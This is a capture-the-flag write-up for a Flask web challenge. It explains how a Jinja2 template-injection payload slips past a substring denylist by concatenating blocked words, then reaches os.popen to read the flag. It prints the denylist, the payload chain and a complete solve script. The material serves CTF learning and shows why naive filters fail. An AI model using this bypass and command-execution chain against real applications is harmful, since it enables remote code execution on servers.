# Curly Zest

**Event:** L3m0n CTF 2026
**Category:** web
**Flag:** `L3m0n{2a90402f81f8f2f471f6f03acdded4e6}`

---

Live Flask webstore only, no handout. `POST /order {item_id, customer_name}`
stores the order in a signed session cookie and redirects to `/note`.
`POST /note {note}` compiles the note as a template and renders it on
`/confirmation`. The description says the note is "personalized" with
`{{ customer_name }}` and `{{ item }}`, and that submissions are "scanned
for anything sketchy." Jinja plus a filter is this event's house style by
now.

::: spoiler Hint
Dot notation isn't the only way to reach an attribute in Jinja. Bracket
access falls back to `getattr()` too - and brackets take a *string*.
:::

## Recon

`{{7*7}}` in the note renders `49` on `/confirmation`: unsandboxed Jinja2
SSTI, no sandbox env. The scanner is a case-insensitive substring denylist
on the raw request body, recovered from `/app/app.py` after getting code
execution:

```python
DENYLIST = ["{%", "__", "class", "mro", "subclasses", "base", "import",
            "system", "popen", "eval", "exec", "config", "self", "request",
            "globals", "builtins", "lipsum", "cycler", "joiner", "namespace"]
...
rendered = jinja2.Template(text).render(          # NOT SandboxedEnvironment
    customer_name=..., item=..., order_id=...)
```

It never parses Jinja - it only looks for literal substrings. Two Jinja
features defeat that outright:

- `~` string concatenation builds any blocked word at render time, so the
  request body never contains it contiguously.
- `[]` bracket access falls back to `getattr()`, so a dynamically built
  attribute name string works where dot notation would need a static
  identifier.

## Building the chain without saying the forbidden words

```
''|attr(('_'~'_')~'cl'~'ass'~('_'~'_'))              -> <class 'str'>
  |attr(('_'~'_')~'m'~'ro'~('_'~'_'))|last            -> <class 'object'>
  |attr(('_'~'_')~'sub'~'cl'~'ass'~'es'~('_'~'_'))()  -> 529 classes
```

Pick the class named `_wrap_close` (it lives in the `os` module), read its
`__init__.__globals__`, and call `popen` - also assembled as `'po'~'pen'`:

```jinja
{{ (''|attr(...class...)|attr(...mro...)|last|attr(...subclasses...)()
    |selectattr(...name...,'equalto','_wrap_close')
    |first|attr(...init...)|attr(...globals...))[('po'~'pen')]('cat /flag.txt').read() }}
```

`/flag.txt` is a symlink to `/tmp/.flag_real` and returns the flag.

::: tabs
### Decoys
`os.environ` dumped through the same globals dict has no `FLAG` in it.
`/app/flag.txt` and `/app/.decoy-tmp-flag` both exist and both resolve to
`L3m0n{bbbb...}` / `L3m0n{cccc...}`.
### Real
`/flag.txt` at the filesystem root is a symlink to `/tmp/.flag_real`,
written by the entrypoint and readable by the app's uid.
:::

::: pitfall
Two infra quirks ate real time on this one, and neither is a bug in the
reasoning:

- Instance TTL is about 15 minutes. Past that, every request returns
  "Instance not found" - restart the instancer rather than debug your own
  payload.
- `app.secret_key` falls back to `secrets.token_hex(32)` when
  `SESSION_SECRET` is unset, so **each gunicorn worker signs with a
  different key**. A request that lands on a different worker than the
  one that signed your cookie silently redirects to `/` with no error.
  The order -> note -> confirmation flow fails roughly half the time and
  has to be retried as a whole sequence, not resumed mid-way.
- The app also rate-limits 30 note submissions per IP per 60s
  (`429 Too many attempts, slow down`) - retry loops need to be gentle,
  not aggressive.
:::

::: spoiler Show the full solve script
```python
#!/usr/bin/env python3
"""Curly Zest - Jinja2 SSTI through a naive substring denylist.

Chain:
  ''|attr('__class__')             -> <class 'str'>
  .__mro__|last                    -> <class 'object'>
  .__subclasses__()                -> 529 classes
  select class named '_wrap_close' (os module)
  .__init__.__globals__['popen']('cat /flag.txt').read() -> flag
"""
import re, sys, time
import requests

CLS = "('_'~'_')~'cl'~'ass'~('_'~'_')"
MRO = "('_'~'_')~'m'~'ro'~('_'~'_')"
SUBS = "('_'~'_')~'sub'~'cl'~'ass'~'es'~('_'~'_')"
NAME = "('_'~'_')~'name'~('_'~'_')"
INIT = "('_'~'_')~'init'~('_'~'_')"
GLOB = "('_'~'_')~'gl'~'obals'~('_'~'_')"
POPN = "('po'~'pen')"

B = "''|attr(%s)|attr(%s)|last|attr(%s)()" % (CLS, MRO, SUBS)
G = "(%s|selectattr(%s,'equalto','_wrap_close')|first|attr(%s)|attr(%s))" % (
    B, NAME, INIT, GLOB)


def payload(cmd):
    return "{{ %s[%s](%r).read() }}" % (G, POPN, cmd)


def run(base, text, tries=40):
    """One order -> note -> confirmation flow. Different gunicorn workers sign
    sessions with different random secrets, so a cookie can land on a worker
    that cannot read it -> silent redirect to '/'. Retry the whole flow."""
    base = base.rstrip("/")
    for _ in range(tries):
        s = requests.Session()
        a = s.post(base + "/order",
                    data={"item_id": "lz-classic", "customer_name": "Alice"},
                    allow_redirects=False, timeout=20)
        if a.status_code != 302 or a.headers.get("location") != "/note":
            continue
        b = s.post(base + "/note", data={"note": text},
                    allow_redirects=False, timeout=20)
        if b.status_code != 302 or b.headers.get("location") != "/confirmation":
            time.sleep(1.5)
            continue
        c = s.get(base + "/confirmation", timeout=20)
        return c.text
    raise SystemExit("gave up after retries")


base = sys.argv[1]
out = run(base, payload("cat /flag.txt"))
m = re.search(r"L3m0n\{[0-9a-f]{32}\}", out)
print("FLAG:", m.group(0) if m else out[:400])
```
:::
